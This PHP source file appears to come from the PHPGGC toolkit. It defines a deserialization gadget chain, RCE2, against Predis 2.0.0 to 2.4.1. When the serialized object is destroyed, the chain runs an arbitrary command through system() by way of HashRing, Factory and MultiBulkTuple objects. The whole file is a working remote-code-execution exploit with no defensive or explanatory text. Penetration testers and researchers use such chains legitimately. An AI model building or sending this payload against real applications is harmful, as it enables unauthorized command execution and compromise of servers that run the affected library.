<?php

namespace GadgetChain\Predis;

class RCE2 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '2.0.0 <= 2.4.1';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The command runs through system(). An exception is thrown after it has run.';

    public function generate(array $parameters)
    {
        $ring = new \Predis\Cluster\Distributor\HashRing($parameters['command']);
        $factory = new \Predis\Connection\Factory([$ring, 'getBySlot']);
        $client = new \Predis\Client($factory);

        return new \Predis\Response\Iterator\MultiBulkTuple($client);
    }
}
